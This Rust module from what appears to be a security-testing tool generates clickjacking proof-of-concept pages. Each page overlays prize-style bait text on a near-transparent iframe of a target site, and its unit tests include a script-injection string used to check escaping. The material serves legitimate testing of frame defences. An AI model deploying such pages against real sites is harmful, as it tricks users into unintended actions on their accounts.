//! Clickbandit (clickjacking) PoC generator.
//!
//! Produce a standalone HTML page that frames a target in an `<iframe>` and
//! overlays bait, demonstrating a missing `X-Frame-Options` /
//! `frame-ancestors` (CSP) defense. The output is inert markup the operator
//! hosts themselves; it sends no traffic on its own.

use crate::{escape_attr, escape_text};

/// Overlay options for the clickjacking PoC.
#[derive(Debug, Clone)]
pub struct ClickbanditOpts {
    /// Bait text shown over the framed target.
    pub bait_text: String,
    /// Iframe opacity (0.0 fully transparent … 1.0 opaque). Real attacks use
    /// ~0.0; a small value is handy for demos so you can see the alignment.
    pub opacity: f32,
}

impl Default for ClickbanditOpts {
    fn default() -> Self {
        Self {
            bait_text: "You have won! Click here to claim your prize.".to_string(),
            opacity: 0.1,
        }
    }
}

/// Build a clickjacking PoC page for `target_url`.
pub fn clickbandit_poc(target_url: &str, opts: &ClickbanditOpts) -> String {
    let url = escape_attr(target_url);
    let bait = escape_text(&opts.bait_text);
    let opacity = opts.opacity.clamp(0.0, 1.0);
    format!(
        "<!doctype html>\n<html>\n<head>\n  <meta charset=\"utf-8\">\n  <title>Clickjacking PoC</title>\n  <style>\n    body {{ margin:0; font-family:sans-serif; }}\n    #bait {{\n      position:absolute; top:0; left:0; z-index:1;\n      width:100%; padding:40px; box-sizing:border-box;\n      font-size:28px; text-align:center; color:#111;\n      background:#ffe; pointer-events:none;\n    }}\n    iframe {{\n      position:absolute; top:0; left:0; z-index:2;\n      width:100%; height:100vh; border:0;\n      opacity:{opacity};\n    }}\n  </style>\n</head>\n<body>\n  <!-- If the target framed below is clickable, it lacks X-Frame-Options /\n       CSP frame-ancestors and is vulnerable to clickjacking. -->\n  <div id=\"bait\">{bait}</div>\n  <iframe src=\"{url}\"></iframe>\n</body>\n</html>\n"
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn embeds_target_in_iframe_and_is_self_contained() {
        let html = clickbandit_poc(
            "https://victim.example/account",
            &ClickbanditOpts::default(),
        );
        assert!(html.contains(r#"<iframe src="https://victim.example/account">"#));
        assert!(html.contains("id=\"bait\""));
        // Self-contained: no external scripts/styles.
        assert!(!html.contains("http://") || html.matches("http").count() == 1);
        assert!(!html.to_lowercase().contains("<script"));
    }

    #[test]
    fn opacity_is_clamped() {
        let html = clickbandit_poc(
            "https://x.example/",
            &ClickbanditOpts {
                bait_text: "hi".into(),
                opacity: 5.0,
            },
        );
        assert!(html.contains("opacity:1"));
    }

    #[test]
    fn bait_and_url_are_escaped() {
        let html = clickbandit_poc(
            "https://x.example/?q=\"><script>",
            &ClickbanditOpts {
                bait_text: "<b>hi</b>".into(),
                opacity: 0.1,
            },
        );
        assert!(!html.contains("\"><script>"));
        assert!(html.contains("&lt;b&gt;hi&lt;/b&gt;"));
    }
}
